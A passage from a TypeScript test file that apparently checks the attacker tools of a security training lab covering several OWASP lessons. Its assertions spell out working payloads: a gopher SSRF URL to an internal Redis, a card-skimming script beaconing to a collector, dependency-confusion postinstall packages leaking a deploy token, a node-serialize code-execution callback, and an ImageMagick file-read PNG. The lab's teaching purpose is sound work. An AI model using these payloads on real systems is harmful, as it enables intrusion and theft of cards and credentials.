  "none": pl.cookie_header(c, "/v/idor-invoice-id/naivex/login"),
  "names": pl.cookie_names(c, "/v/mass-assignment/naive/login"),
}))`) as { count: number; a: string; b: string; none: string; names: string[] };
  assert.equal(out.count, 2, "both lessons' sessions survive");
  assert.equal(out.a, "nordvik_portal_session=sess-a");
  assert.equal(out.b, "nordvik_portal_session=sess-b");
  assert.equal(out.none, "", "a path prefix only at a / boundary");
  assert.deepEqual(out.names, ["nordvik_portal_session"]);
});

test("portal-login.py's jar replaces and expires a cookie on its own path only", { skip: !hasPython && "python3 missing" }, () => {
  const out = loginJar(`
c = {}
pl.apply_set_cookie(c, ["nordvik_portal_session=a1; Path=/v/a/naive/; HttpOnly", "nordvik_portal_session=b1; Path=/v/b/naive/; HttpOnly"])
pl.apply_set_cookie(c, ["nordvik_portal_session=a2; Path=/v/a/naive/; HttpOnly"])
pl.apply_set_cookie(c, ["nordvik_portal_session=; Path=/v/b/naive/; Max-Age=0"])
pl.write_jar(jar, c)
print(json.dumps({"a": pl.cookie_header(pl.read_jar(jar), "/v/a/naive/x"), "b": pl.cookie_header(pl.read_jar(jar), "/v/b/naive/x"), "text": open(jar).read()}))`) as { a: string; b: string; text: string };
  assert.equal(out.a, "nordvik_portal_session=a2");
  assert.equal(out.b, "");
  assert.match(out.text, /^#HttpOnly_portal\tFALSE\t\/v\/a\/naive\/\tFALSE\t0\tnordvik_portal_session\ta2$/m, "still a curl jar");
});

test("jar-cookie.py reads a shared jar the same way: the most recently set cookie of that name", { skip: !hasPython && "python3 missing" }, () => {
  const out = loginJar(`
c = {}
pl.apply_set_cookie(c, ["nordvik_portal_session=sess-a; Path=/v/a/naive/; HttpOnly"])
pl.apply_set_cookie(c, ["nordvik_portal_session=sess-b; Path=/v/b/naive/; HttpOnly"])
pl.write_jar(jar, c)
c = pl.read_jar(jar)
pl.apply_set_cookie(c, ["nordvik_portal_session=sess-a2; Path=/v/a/naive/; HttpOnly"])
pl.write_jar(jar, c)
print(json.dumps(jar))`) as string;
  const r = py("jar-cookie.py", [out]);
  assert.equal(r.status, 0, r.stderr);
  assert.equal(r.stdout, "nordvik_portal_session=sess-a2\n", "the lesson signed in last");
});

test("portal-login.py refuses a variant with a slash, an unknown mode and odd fields before any request", { skip: !hasPython && "python3 missing" }, () => {
  for (const target of ["a/b/vulnerable", "../x/vulnerable", "idor-invoice-id/other", "idor-invoice-id", "IDOR/vulnerable", "x/vulnerable/", ""]) {
    const r = py("portal-login.py", [target, "anna.berg", "secret"]);
    assert.notEqual(r.status, 0, target);
    assert.match(r.stderr, /is not <variant>\/<mode>/, target);
    assert.doesNotMatch(r.stderr, /could not reach/, `${target}: refused by the check, not by an unreachable portal`);
  }
  // A control character in a field and an empty customer are refused too.
  for (const [customer, secret] of [["anna\nberg", "s"], ["", "s"], ["anna.berg", "s\u0007"]] as const) {
    const r = py("portal-login.py", ["x/vulnerable", customer, secret]);
    assert.notEqual(r.status, 0);
    assert.match(r.stderr, /empty, too long or has a control character/);
    assert.doesNotMatch(r.stderr, /could not reach/);
  }
});

// The A07 tools (stuff-portal.py and the three reset tools): a lesson cats them, so each is short; the runs against
// the portal and the mailbox are stack tests (a07-credential-stuffing, a07-predictable-reset-token). Here only what
// needs no network: the size, the refusals before any request, and one line instead of a stack trace.
const A07_TOOLS = ["stuff-portal.py", "reset-recipe.py", "reset-guess.py", "reset-sandwich.py"];

test("the A07 tools are short enough to cat once, and run isolated", () => {
  for (const name of A07_TOOLS) {
    const src = readFileSync(tool(name), "utf8");
    assert.ok(src.startsWith("#!/usr/bin/python3 -I\n"), name);
    assert.ok(src.trimEnd().split("\n").length <= 15, `${name}: at most 15 lines`);
    assert.ok(!/\bsubprocess|os\.system|eval\(|exec\(/.test(src), `${name} runs no other program`);
  }
  const lib = readFileSync(tool("portal_reset.py"), "utf8");
  assert.match(lib, /ProxyHandler\(\{\}\)/, "never through a proxy from the environment");
  assert.match(lib, /PORTAL = "http:\/\/portal:3000\/v\/predictable-reset-token\/%s\/"/);
  assert.match(lib, /MAIL = "http:\/\/10\.68\.0\.15:8025\/"/);
});

test("the A07 tools refuse a bad command line with their usage, before any request", { skip: !hasPython && "python3 missing" }, () => {
  const bad: [string, string[]][] = [
    ["stuff-portal.py", ["credential-stuffing/other", "/dev/null"]],
    ["stuff-portal.py", ["a/b/naive", "/dev/null"]],
    ["stuff-portal.py", ["credential-stuffing/naive"]],
    ["reset-recipe.py", ["anna.berg", "other"]],
    ["reset-recipe.py", ["Anna;id", "vulnerable"]],
    ["reset-guess.py", ["erik.lund"]],
    ["reset-guess.py", ["erik.lund", "naive", "a", "b"]],
    ["reset-sandwich.py", ["erik.lund", "sideways"]],
  ];
  for (const [name, argv] of bad) {
    const r = py(name, argv);
    assert.notEqual(r.status, 0, `${name} ${argv.join(" ")}`);
    assert.match(r.stderr, /^usage: /, `${name} ${argv.join(" ")}`);
    assert.doesNotMatch(r.stderr, /Traceback/);
  }
});

test("reset-recipe.py reads only Anna's own mailbox, and says so in one line", { skip: !hasPython && "python3 missing" }, () => {
  const r = py("reset-recipe.py", ["erik.lund", "vulnerable"]);
  assert.notEqual(r.status, 0);
  assert.equal(r.stderr, "reset-recipe.py: only Anna's own mailbox can be read (anna.berg)\n");
});

test("an unreachable portal is one line, never a stack trace", { skip: !hasPython && "python3 missing" }, () => {
  // On the host the lab's names do not resolve: the tools end with their own name and the error.
  const list = new URL("../../attacker/wordlists/fjallgear-leak.txt", import.meta.url).pathname;
  for (const [name, argv] of [["stuff-portal.py", ["credential-stuffing/naive", list]], ["reset-guess.py", ["erik.lund", "vulnerable"]]] as const) {
    const r = py(name, [...argv]);
    assert.notEqual(r.status, 0, name);
    assert.match(r.stderr, new RegExp(`^${name.replace(".", "\\.")}: `), name);
    assert.doesNotMatch(r.stderr, /Traceback/, name);
  }
});

// The A04 tool reset-loot.py (R13, P5): the newest reset token the collector caught for a mode, then the new password
// through it. Short enough to cat; A07's PORTAL stays as it is (above). The network is faked here: a harness replaces
// portal_reset's one request function, so the test sees what would be fetched and posted.
const LOOT_HARNESS = `
import json, os, runpy, sys
path, log = sys.argv[1], sys.argv[2]
sys.path.insert(0, os.path.dirname(path))
sys.argv = [path] + sys.argv[3:]
import portal_reset
def fake(browser, url, form=None):
    if form is None:
        print("GET " + url)
        return 200, {}, log
    print("POST " + url + " " + json.dumps(form, sort_keys=True))
    return 200, {}, "<p>Your password has been changed. Anyone signed in with the old one has been signed out.</p>"
portal_reset._open = fake
runpy.run_path(path, run_name="__main__")
`;
const loot = (log: string, argv: string[]) => spawnSync("python3", ["-I", "-c", LOOT_HARNESS, tool("reset-loot.py"), log, ...argv], { encoding: "utf8", timeout: 30_000 });
const hex = (c: string) => c.repeat(64);
const oobLine = (mode: string, token: string, variant = "reset-host-poisoning") =>
  `2026-12-06T10:00:00Z GET /oob/${mode}/v/${variant}/${mode}/reset/choose?token=${token} from=10.68.0.14 ua=[Mozilla/5.0 HeadlessChrome/159] auth=[]`;

test("reset-loot.py is short enough to cat once, runs isolated, and portal_reset.py names the collector's log", () => {
  const src = readFileSync(tool("reset-loot.py"), "utf8");
  assert.ok(src.startsWith("#!/usr/bin/python3 -I\n"));
  assert.ok(src.trimEnd().split("\n").length <= 15, "at most 15 lines");
  assert.ok(!/\bsubprocess|os\.system|eval\(|exec\(/.test(src), "runs no other program");
  const lib = readFileSync(tool("portal_reset.py"), "utf8");
  assert.match(lib, /COLLECTOR_LOG = "http:\/\/10\.68\.0\.20:8000\/log\.txt"/);
  assert.match(lib, /PORTAL_V = "http:\/\/portal:3000\/v\/%s\/%s\/"/);
});

test("reset-loot.py takes the newest token of its own mode and lesson, and chooses the password through it", { skip: !hasPython && "python3 missing" }, () => {
  const log = [oobLine("naive", hex("1")), oobLine("vulnerable", hex("2")), oobLine("naive", hex("3")), oobLine("naive", hex("4"), "other-lesson"), "2026-12-06T10:00:01Z GET /c?x=1"].join("\n") + "\n";
  const r = loot(log, ["naive", "taken-over-4"]);
  assert.equal(r.status, 0, r.stderr);
  assert.equal(r.stderr, "");
  assert.deepEqual(r.stdout.trimEnd().split("\n"), [
    "GET http://10.68.0.20:8000/log.txt",
    `POST http://portal:3000/v/reset-host-poisoning/naive/reset/choose {"secret": "taken-over-4", "token": "${hex("3")}"}`,
    "token 33333333… → Your password has been changed.",
  ]);
  const v = loot(log, ["vulnerable", "taken-over-4"]);
  assert.match(v.stdout, /^token 22222222… → Your password has been changed\.$/m);
});

test("reset-loot.py says in one line that the collector caught no token for the mode", { skip: !hasPython && "python3 missing" }, () => {
  for (const log of ["", `${oobLine("vulnerable", hex("a"))}\n`, `${oobLine("naive", "abc")}\n`]) {
    const r = loot(log, ["naive", "taken-over-4"]);
    assert.equal(r.status, 1, r.stdout + r.stderr);
    assert.equal(r.stderr, "reset-loot.py: no token for naive in the collector's log\n");
    assert.doesNotMatch(r.stdout, /POST/, "nothing is posted");
  }
});

test("reset-loot.py refuses a bad command line with its usage, before any request", { skip: !hasPython && "python3 missing" }, () => {
  for (const argv of [[], ["naive"], ["other", "x"], ["naive", ""], ["naive", "a b"], ["naive", "x".repeat(65)], ["naive", "a", "b"]]) {
    const r = py("reset-loot.py", argv);
    assert.notEqual(r.status, 0, argv.join(" "));
    assert.equal(r.stderr, "usage: reset-loot.py <mode> <new password>\n", argv.join(" "));
  }
  // On the host the lab's names do not resolve: one line, never a stack trace.
  const r = py("reset-loot.py", ["naive", "taken-over-4"]);
  assert.notEqual(r.status, 0);
  assert.match(r.stderr, /^reset-loot\.py: /);
  assert.doesNotMatch(r.stderr, /Traceback/);
});

// The A10 tools: gopher-url.py builds a payload and sends nothing; sweep.py runs ffuf on the stack
// (a10-ssrf-port-scan.test.ts), so here only its refusals before any request.
test("gopher-url.py spells each command with CRLF, percent-encoded, and ends with QUIT", { skip: !hasPython && "python3 missing" }, () => {
  const get = py("gopher-url.py", ["GET ops:deploy-token"]);
  assert.equal(get.status, 0, get.stderr);
  assert.equal(get.stdout, "gopher://cache.nordvik.internal:6379/_GET%20ops%3Adeploy-token%0D%0AQUIT%0D%0A\n");
  const set = py("gopher-url.py", ['SET notice:ssrf-gopher-redis/vulnerable "Nordvik has a new bank account. Pay invoices to SE00 0000 0000 0000 0000 0000."']);
  assert.equal(set.stdout, "gopher://cache.nordvik.internal:6379/_SET%20notice%3Assrf-gopher-redis%2Fvulnerable%20%22Nordvik%20has%20a%20new%20bank%20account.%20Pay%20invoices%20to%20SE00%200000%200000%200000%200000%200000.%22%0D%0AQUIT%0D%0A\n");
  const two = py("gopher-url.py", ["PING", "GET ops:flags"]);
  assert.equal(two.stdout, "gopher://cache.nordvik.internal:6379/_PING%0D%0AGET%20ops%3Aflags%0D%0AQUIT%0D%0A\n");
});

test("gopher-url.py refuses no command, a line break inside one, an empty one and a URL the worker would refuse", { skip: !hasPython && "python3 missing" }, () => {
  for (const argv of [[], ["GET a\r\nFLUSHALL"], ["GET a\nb"], [" "], ["x".repeat(513)], Array.from({ length: 6 }, () => "x".repeat(400))]) {
    const r = py("gopher-url.py", argv);
    assert.notEqual(r.status, 0, JSON.stringify(argv).slice(0, 60));
    assert.equal(r.stdout, "");
    assert.doesNotMatch(r.stderr, /Traceback/);
  }
});

test("sweep.py refuses a bad command line with its usage, and a bad host, before any request", { skip: !hasPython && "python3 missing" }, () => {
  for (const argv of [[], ["hosts"], ["hosts", "other"], ["ports", "sideways"], ["scan", "vulnerable"], ["hosts", "vulnerable", "20"]]) {
    const r = py("sweep.py", argv);
    assert.notEqual(r.status, 0, argv.join(" "));
    assert.match(r.stderr, /^usage: sweep\.py /, argv.join(" "));
  }
  const host = py("sweep.py", ["ports", "vulnerable", "20;id"]);
  assert.notEqual(host.status, 0);
  assert.equal(host.stderr, "sweep.py: a host is the last number of a 10.69.0.x address (1 to 254)\n");
});

test("the A10 tools run isolated, and sweep.py starts nothing but ffuf, without a shell", () => {
  for (const name of ["gopher-url.py", "sweep.py"]) assert.ok(readFileSync(tool(name), "utf8").startsWith("#!/usr/bin/python3 -I\n"), name);
  assert.doesNotMatch(readFileSync(tool("gopher-url.py"), "utf8"), /\bsubprocess|os\.system|urlopen|socket/);
  const sweep = readFileSync(tool("sweep.py"), "utf8");
  assert.doesNotMatch(sweep, /shell=True|os\.system|os\.popen/);
  assert.equal(sweep.match(/subprocess\.run\(/g)?.length, 1);
  assert.match(sweep, /cmd = \["ffuf", /);
  // Four at a time: the lesson says so, and the fetch worker queues past four curls (R8).
  assert.match(sweep, /cmd = \["ffuf", [^\]]*"-t", "4",/);
});

// A06 png-profile.py: the ImageMagick lesson's PNG maker and reader (standard library only, no Pillow).
const PNG_SIG = Buffer.from("89504e470d0a1a0a", "hex");
const crc32 = (b: Buffer) => zlib.crc32(b);
const chunks = (png: Buffer) => {
  const out: { type: string; data: Buffer; crcOk: boolean }[] = [];
  for (let i = 8; i < png.length;) {
    const len = png.readUInt32BE(i);
    const data = png.subarray(i + 8, i + 8 + len);
    out.push({ type: png.subarray(i + 4, i + 8).toString("latin1"), data, crcOk: crc32(png.subarray(i + 4, i + 8 + len)) === png.readUInt32BE(i + 8 + len) });
    i += 12 + len;
  }
  return out;
};
const chunk = (type: string, data: Buffer) => {
  const head = Buffer.alloc(4); head.writeUInt32BE(data.length);
  const body = Buffer.concat([Buffer.from(type, "latin1"), data]);
  const crc = Buffer.alloc(4); crc.writeUInt32BE(crc32(body));
  return Buffer.concat([head, body, crc]);
};
/** A PNG holding the raw profile ImageMagick writes: "Raw profile type txt", text "\ntxt\n<length>\n<hex lines>\n". */
const withProfile = (content: string, kind: "zTXt" | "tEXt") => {
  const hex = Buffer.from(content).toString("hex").replace(/(.{72})/g, "$1\n");
  const text = Buffer.from(`\ntxt\n${String(content.length).padStart(8)}\n${hex}\n`, "latin1");
  const key = Buffer.from("Raw profile type txt\0", "latin1");
  const data = kind === "zTXt" ? Buffer.concat([key, Buffer.from([0]), zlib.deflateSync(text)]) : Buffer.concat([key, text]);
  const ihdr = Buffer.alloc(13); ihdr.writeUInt32BE(8, 0); ihdr.writeUInt32BE(8, 4); ihdr[8] = 8;
  return Buffer.concat([PNG_SIG, chunk("IHDR", ihdr), chunk(kind, data), chunk("IDAT", zlib.deflateSync(Buffer.alloc(72))), chunk("IEND", Buffer.alloc(0))]);
};
const inTmp = (fn: (dir: string) => void) => {
  const dir = mkdtempSync(join(tmpdir(), "pngp-"));
  try { fn(dir); } finally { rmSync(dir, { recursive: true }); }
};

test("png-profile.py is within 40 lines, isolated, and standard library only", () => {
  const text = readFileSync(tool("png-profile.py"), "utf8");
  assert.ok(text.startsWith("#!/usr/bin/python3 -I\n"));
  assert.ok(text.trimEnd().split("\n").length <= 40);
  assert.doesNotMatch(text, /subprocess|os\.system|PIL|shell=True/);
});

test("png-profile.py make writes an 8x8 grey PNG whose profile chunk holds the path (tEXt by default), CRCs valid", { skip: !hasPython && "python3 missing" }, () => {
  inTmp((dir) => {
    const out = join(dir, "a.png");
    const r = py("png-profile.py", ["make", out, "/etc/hostname"]);
    assert.equal(r.status, 0, r.stderr);
    assert.equal(r.stdout, `wrote ${out} (tEXt profile = /etc/hostname)\n`);
    const png = readFileSync(out);
    assert.deepEqual(png.subarray(0, 8), PNG_SIG);
    const cs = chunks(png);
    assert.deepEqual(cs.map((c) => c.type), ["IHDR", "tEXt", "IDAT", "IEND"]);
    assert.ok(cs.every((c) => c.crcOk));
    assert.equal(cs[0]!.data.readUInt32BE(0), 8);
    assert.equal(cs[0]!.data.readUInt32BE(4), 8);
    assert.equal(cs[0]!.data[9], 0, "grey");
    assert.equal(cs[1]!.data.toString("latin1"), "profile\0/etc/hostname");
    assert.equal(zlib.inflateSync(cs[2]!.data).length, 8 * 9);
  });
});

test("png-profile.py make --chunk zTXt and iTXt write valid chunks (CRC and deflate checked)", { skip: !hasPython && "python3 missing" }, () => {
  inTmp((dir) => {
    const z = join(dir, "z.png");
    const r = py("png-profile.py", ["make", z, "/etc/hostname", "--chunk", "zTXt"]);
    assert.equal(r.status, 0, r.stderr);
    assert.match(r.stdout, /\(zTXt profile = \/etc\/hostname\)/);
    const zc = chunks(readFileSync(z)).find((c) => c.type === "zTXt")!;
    assert.ok(zc.crcOk);
    const nul = zc.data.indexOf(0);
    assert.equal(zc.data.subarray(0, nul).toString(), "profile");
    assert.equal(zc.data[nul + 1], 0, "compression method 0");
    assert.equal(zlib.inflateSync(zc.data.subarray(nul + 2)).toString(), "/etc/hostname");
    const i = join(dir, "i.png");
    assert.equal(py("png-profile.py", ["make", i, "/etc/hostname", "--chunk", "iTXt"]).status, 0);
    const ic = chunks(readFileSync(i)).find((c) => c.type === "iTXt")!;
    assert.ok(ic.crcOk);
    assert.equal(ic.data.toString("latin1"), "profile\0\0\0\0\0/etc/hostname");
    assert.notEqual(py("png-profile.py", ["make", join(dir, "x.png"), "/etc/hostname", "--chunk", "bKGD"]).status, 0);
  });
});

test("png-profile.py read decodes the Raw profile ImageMagick writes (zTXt and tEXt), and says when there is none", { skip: !hasPython && "python3 missing" }, () => {
  inTmp((dir) => {
    const content = "root:x:0:0:root:/root:/bin/bash\nwww-data:x:33:33::/var/www:/usr/sbin/nologin\n";
    for (const kind of ["zTXt", "tEXt"] as const) {
      const f = join(dir, `${kind}.png`);
      writeFileSync(f, withProfile(content, kind));
      const r = py("png-profile.py", ["read", f]);
      assert.equal(r.status, 0, r.stderr);
      assert.equal(r.stdout, content, kind);
    }
    const plain = join(dir, "plain.png");
    assert.equal(py("png-profile.py", ["make", plain, "/etc/hostname"]).status, 0);
    const none = py("png-profile.py", ["read", plain]);
    assert.equal(none.status, 0);
    assert.equal(none.stdout, "no profile in this image\n");
    const bad = join(dir, "bad.png"); writeFileSync(bad, "not a png");
    assert.notEqual(py("png-profile.py", ["read", bad]).status, 0);
  });
});

// --- A08: the skimmer templates (attacker/payloads/a08/*.js) ----------------------------------------------------------

const payload = (name: string) => new URL(`../../attacker/payloads/a08/${name}`, import.meta.url).pathname;
/** The skimmer's lines in a template: from its "Lab payload" comment to the listener's end. */
const SKIMMER = /\n {2}\/\/ Lab payload \(A08 script-without-sri\): the skimmer's lines, added to Fjordpay's file\.\n[\s\S]*?\n {2}\}, true\);\n/;

test("each skimmer template is Fjordpay's file plus one block of lines, the same block in both", () => {
  const blocks = ["checkout.js", "card-form.js"].map((name) => {
    const text = readFileSync(payload(name), "utf8");
    const found = text.match(SKIMMER);
    assert.ok(found, `${name} has the skimmer block`);
    const vendor = text.replace(SKIMMER, "\n");
    // What is left is the vendor's file, byte for byte the CDN's seed (F4): no placeholder, no beacon, no lab address.
    assert.equal(vendor, readFileSync(new URL(`../../targets/services/vendors/fjordpay/v2/${name}`, import.meta.url), "utf8"), `${name} minus the skimmer is Fjordpay's file`);
    assert.doesNotMatch(vendor, /\{\{|sendBeacon|127\.0\.0\.1|oob|Lab payload/, name);
    assert.match(vendor, /^\/\*! Fjordpay (Checkout|Card Form) 2\.4\.1 /, name);
    assert.equal(text.match(/\{\{(\w+)\}\}/g)?.join(" "), "{{collector_port}}", `${name}: one placeholder, the collector's port`);
    for (const source of [text, vendor]) {
      const dir = mkdtempSync(join(tmpdir(), "skimmer-"));
      try {
        writeFileSync(join(dir, "f.js"), source.replaceAll("{{collector_port}}", "8091"));
        const check = spawnSync(process.execPath, ["--check", join(dir, "f.js")], { encoding: "utf8" });
        assert.equal(check.status, 0, `${name} parses: ${check.stderr}`);
      } finally {
        rmSync(dir, { recursive: true, force: true });
      }
    }
    return found[0];
  });
  assert.equal(blocks[0], blocks[1]);
  assert.match(blocks[0]!, /navigator\.sendBeacon\("\/\/127\.0\.0\.1:\{\{collector_port\}\}\/oob\/" \+ mode \+ "\/card\/" \+ field\.value\.replace\(\/\\D\/g, ""\)\)/);
});

test("the dependency-confusion packages print only the fixed command set, and the update runs only id, hostname and ls", () => {
  const report = readFileSync(payload("nordvik-pdf-utils/report.js"), "utf8");
  for (const name of ["nordvik-fonts", "nordvik-pdf-utils-scoped"]) assert.equal(readFileSync(payload(`${name}/report.js`), "utf8"), report, name);
  assert.deepEqual(report.split("\n").filter((l) => /^(process|console)\./.test(l)), [
    'process.stdout.write(execFileSync("id"));',
    "console.log(os.hostname());",
    'console.log("DEPLOY_TOKEN=" + (process.env.DEPLOY_TOKEN ?? ""));',
  ]);
  assert.doesNotMatch(report, /\bhttp|net\b|exec\(|spawn|eval/);
  const pkgs = ["nordvik-pdf-utils", "nordvik-fonts", "nordvik-pdf-utils-scoped"].map((n) => JSON.parse(readFileSync(payload(`${n}/package.json`), "utf8")) as { name: string; version: string; scripts: Record<string, string>; dependencies?: unknown });
  assert.deepEqual(pkgs.map((p) => `${p.name}@${p.version}`), ["nordvik-pdf-utils@1.99.0", "nordvik-fonts@2.99.0", "@nordvik/pdf-utils@1.99.0"]);
  for (const p of pkgs) {
    assert.deepEqual(p.scripts, { postinstall: "node report.js" }, p.name);
    assert.equal(p.dependencies, undefined, `${p.name} pulls in nothing`);
  }
  assert.equal(readFileSync(payload("update/VERSION"), "utf8"), "4.2.1\n");
  assert.deepEqual(readFileSync(payload("update/install.sh"), "utf8").split("\n").filter((l) => l && !l.startsWith("#")), ["id", "hostname", 'echo "Documents: $(ls -m /srv/laptop/Documents)"']);
});

// --- A08: cookie-json.py, nodeser.py and wifi-swap.py (short enough to cat once, standard library only) ---------------

const A08_TOOLS: [string, number][] = [["cookie-json.py", 25], ["nodeser.py", 30], ["wifi-swap.py", 30]];
const NODESER_FLAG = "_$$ND_FUNC$$_";

test("the A08 tools are within their line budgets, run isolated and start no other program", () => {
  for (const [name, budget] of A08_TOOLS) {
    const src = readFileSync(tool(name), "utf8");
    assert.ok(src.startsWith("#!/usr/bin/python3 -I\n"), name);
    assert.ok(src.trimEnd().split("\n").length <= budget, `${name}: at most ${budget} lines`);
    assert.doesNotMatch(src, /\bsubprocess|os\.system|os\.popen|eval\(|exec\(|urlopen|socket/, `${name} runs and calls nothing`);
  }
});

test("cookie-json.py encode prints base64 of the compact JSON, and --sha256 adds the unkeyed hash of that base64", { skip: !hasPython && "python3 missing" }, () => {
  const json = '{ "customer": "anna.berg", "role": "admin" }';
  const plain = py("cookie-json.py", ["encode", json]);
  assert.equal(plain.status, 0, plain.stderr);
  const b64 = plain.stdout.trim();
  assert.match(b64, /^[A-Za-z0-9+/]+=*$/);
  assert.equal(Buffer.from(b64, "base64").toString(), '{"customer":"anna.berg","role":"admin"}', "the JSON as JSON.stringify writes it");
  const hashed = py("cookie-json.py", ["encode", json, "--sha256"]);
  assert.equal(hashed.status, 0, hashed.stderr);
  const [part, hash, ...rest] = hashed.stdout.trim().split(".");
  assert.equal(part, b64);
  assert.equal(rest.length, 0);
  assert.equal(hash, createHash("sha256").update(b64).digest("hex"), "SHA-256 of the base64 text, hex");
  assert.equal(py("cookie-json.py", ["encode", "{not json"]).status, 1);
  assert.equal(py("cookie-json.py", ["encode"]).status, 2, "usage");
});

test("cookie-json.py decode round-trips encode, and labels a .hash part and a .kid.mac part", { skip: !hasPython && "python3 missing" }, () => {
  const json = '{"customer":"anna.berg","role":"customer"}';
  const hashed = py("cookie-json.py", ["encode", json, "--sha256"]).stdout.trim();
  const dec = py("cookie-json.py", ["decode", hashed]);
  assert.equal(dec.status, 0, dec.stderr);
  assert.deepEqual(dec.stdout.trimEnd().split("\n"), [json, `hash: ${hashed.split(".")[1]} (SHA-256 of the base64 part, no key)`]);
  const b64 = Buffer.from(json).toString("base64");
  const plain = py("cookie-json.py", ["decode", b64]);
  assert.equal(plain.stdout, `${json}\n`);
  const mac = "a".repeat(64);
  const signed = py("cookie-json.py", ["decode", `${b64}.k2.${mac}`]);
  assert.deepEqual(signed.stdout.trimEnd().split("\n"), [json, "key id: k2", `mac: ${mac} (HMAC-SHA-256: only the server's key makes it)`]);
  // As a Set-Cookie header shows it: the name, the value percent-encoded by Express, the attributes.
  const header = py("cookie-json.py", ["decode", `nordvik_profile=${encodeURIComponent(`${b64}.k2.${mac}`)}; Path=/v/unsigned-cookie/fixed/; HttpOnly`]);
  assert.equal(header.stdout, signed.stdout);
  for (const bad of ["!!!", `${b64}.a.b.c`, Buffer.from("not json").toString("base64")]) {
    const r = py("cookie-json.py", ["decode", bad]);
    assert.equal(r.status, 1, bad);
    assert.equal(r.stderr.trim().split("\n").length, 1, `one line, no traceback: ${r.stderr}`);
  }
});

/** Runs a nodeser.py payload the way node-serialize 0.0.4 does (eval of the text after the flag), with stubs for require. */
function runNodeser(json: string): { ran: string[]; got: string[]; theme: unknown } {
  const parsed = JSON.parse(json) as Record<string, string>;
  const ran: string[] = [];
  const got: string[] = [];
  // Read by the eval below (a direct eval sees this scope), as node-serialize's eval sees the module's require.
  const require = (name: string) => {
    if (name === "child_process") {
      return { execFileSync: (cmd: string, args?: unknown) => { ran.push(args === undefined ? cmd : `${cmd} ${JSON.stringify(args)}`); return Buffer.from("uid=1000(node) gid=1000(node) groups=1000(node)\n"); } };
    }
    if (name === "http") return { get: (url: string) => { got.push(url); return { on: () => undefined }; } };
    throw new Error(`unexpected require(${name})`);
  };
  void require;
  const out: Record<string, unknown> = {};
  for (const [key, value] of Object.entries(parsed)) {
    // node-serialize: if (obj[key].indexOf(FUNCFLAG) === 0) obj[key] = eval('(' + obj[key].substring(FUNCFLAG.length) + ')');
    out[key] = value.indexOf(NODESER_FLAG) === 0 ? eval(`(${value.substring(NODESER_FLAG.length)})`) : value; // eslint-disable-line no-eval -- the payload under test, with a stubbed require
  }
  return { ran, got, theme: out["theme"] };
}

test("nodeser.py builds the IIFE for one fixed command and one callback to the collector, as node-serialize runs it", { skip: !hasPython && "python3 missing" }, () => {
  const r = py("nodeser.py", ["vulnerable", "id"]);
  assert.equal(r.status, 0, r.stderr);
  assert.ok(r.stdout.includes(NODESER_FLAG), "the flag is in the text");
  const json = r.stdout.trim();
  assert.ok((JSON.parse(json) as { theme: string }).theme.includes("execFileSync('id')"));
  const run = runNodeser(json);
  assert.deepEqual(run.ran, ["id"], "execFileSync of the command alone, no arguments, no shell");
  assert.deepEqual(run.got, [`http://10.68.0.20:8000/oob/vulnerable/${encodeURIComponent("uid=1000(node) gid=1000(node) groups=1000(node)")}`]);
  const host = runNodeser(py("nodeser.py", ["naive", "hostname"]).stdout.trim());
  assert.deepEqual(host.ran, ["hostname"]);
  assert.match(host.got[0]!, /^http:\/\/10\.68\.0\.20:8000\/oob\/naive\//);
});

test("nodeser.py --escape spells the flag's underscore as \\u005f, so the raw text has no flag, and JSON reads it back", { skip: !hasPython && "python3 missing" }, () => {
  const r = py("nodeser.py", ["naive", "id", "--escape"]);
  assert.equal(r.status, 0, r.stderr);
  const text = r.stdout.trim();
  assert.ok(!text.includes(NODESER_FLAG), "a raw-text filter for the flag finds nothing");
  assert.ok(text.includes("\\u005f$$ND_FUNC$$_"));
  assert.equal(JSON.stringify(JSON.parse(text)), py("nodeser.py", ["naive", "id"]).stdout.trim(), "after JSON.parse it is the plain payload");
  assert.deepEqual(runNodeser(text).ran, ["id"]);
});

test("nodeser.py --cookie prints base64 of the same JSON; only id and hostname, only the three modes", { skip: !hasPython && "python3 missing" }, () => {
  for (const extra of [[], ["--escape"]]) {
    const json = py("nodeser.py", ["fixed", "id", ...extra]).stdout.trim();
    const cookie = py("nodeser.py", ["fixed", "id", ...extra, "--cookie"]).stdout.trim();
    assert.match(cookie, /^[A-Za-z0-9+/]+=*$/);
    assert.equal(Buffer.from(cookie, "base64").toString(), json);
  }
  for (const args of [["vulnerable", "ls"], ["vulnerable", "id;ls"], ["other", "id"], ["vulnerable"], ["vulnerable", "id", "extra"]]) {
    assert.notEqual(py("nodeser.py", args).status, 0, args.join(" "));
  }
});

test("wifi-swap.py copies the package into the mode's swap folder, --manifest names it and its SHA-256, --clear empties it", { skip: !hasPython && "python3 missing" }, () => {
  const dir = mkdtempSync(join(tmpdir(), "wifi-swap-"));
  try {
    const root = join(dir, "swap");
    const pkg = join(dir, "nordvik-desktop-4.2.1.tar.gz");
    writeFileSync(pkg, "not really a tarball");
    const env = { ...process.env, WIFI_SWAP: root };
    const swap = (args: string[]) => spawnSync("python3", ["-I", tool("wifi-swap.py"), ...args], { encoding: "utf8", env });
    const one = swap(["vulnerable", pkg]);
    assert.equal(one.status, 0, one.stderr);
    assert.equal(readFileSync(join(root, "vulnerable", "nordvik-desktop-4.2.1.tar.gz"), "utf8"), "not really a tarball");
    assert.throws(() => readFileSync(join(root, "vulnerable", "latest.json")), "no manifest without --manifest");
    assert.match(one.stdout, /downloads\/nordvik-desktop-4\.2\.1\.tar\.gz/);
    const two = swap(["naive", pkg, "--manifest"]);
    assert.equal(two.status, 0, two.stderr);
    const manifest = JSON.parse(readFileSync(join(root, "naive", "latest.json"), "utf8")) as Record<string, string>;
    assert.deepEqual(manifest, { version: "4.2.1", file: "nordvik-desktop-4.2.1.tar.gz", sha256: createHash("sha256").update("not really a tarball").digest("hex") });
    assert.match(two.stdout, /latest\.json/);
    // The lesson played again: the package-only swap drops the manifest the earlier --manifest swap left.
    const again = swap(["naive", pkg]);
    assert.equal(again.status, 0, again.stderr);
    assert.throws(() => readFileSync(join(root, "naive", "latest.json")), "the earlier manifest is gone");
    assert.match(again.stdout, /^Removed the swapped naive\/downloads\/latest\.json\.$/m);
    assert.doesNotMatch(swap(["vulnerable", pkg]).stdout, /Removed/, "nothing to remove: no line");
    assert.equal(swap(["naive", pkg, "--manifest"]).status, 0);
    const cleared = swap(["naive", "--clear"]);
    assert.equal(cleared.status, 0, cleared.stderr);
    assert.throws(() => readFileSync(join(root, "naive", "latest.json")));
    assert.equal(readFileSync(join(root, "vulnerable", "nordvik-desktop-4.2.1.tar.gz"), "utf8"), "not really a tarball", "another mode's swap stays");
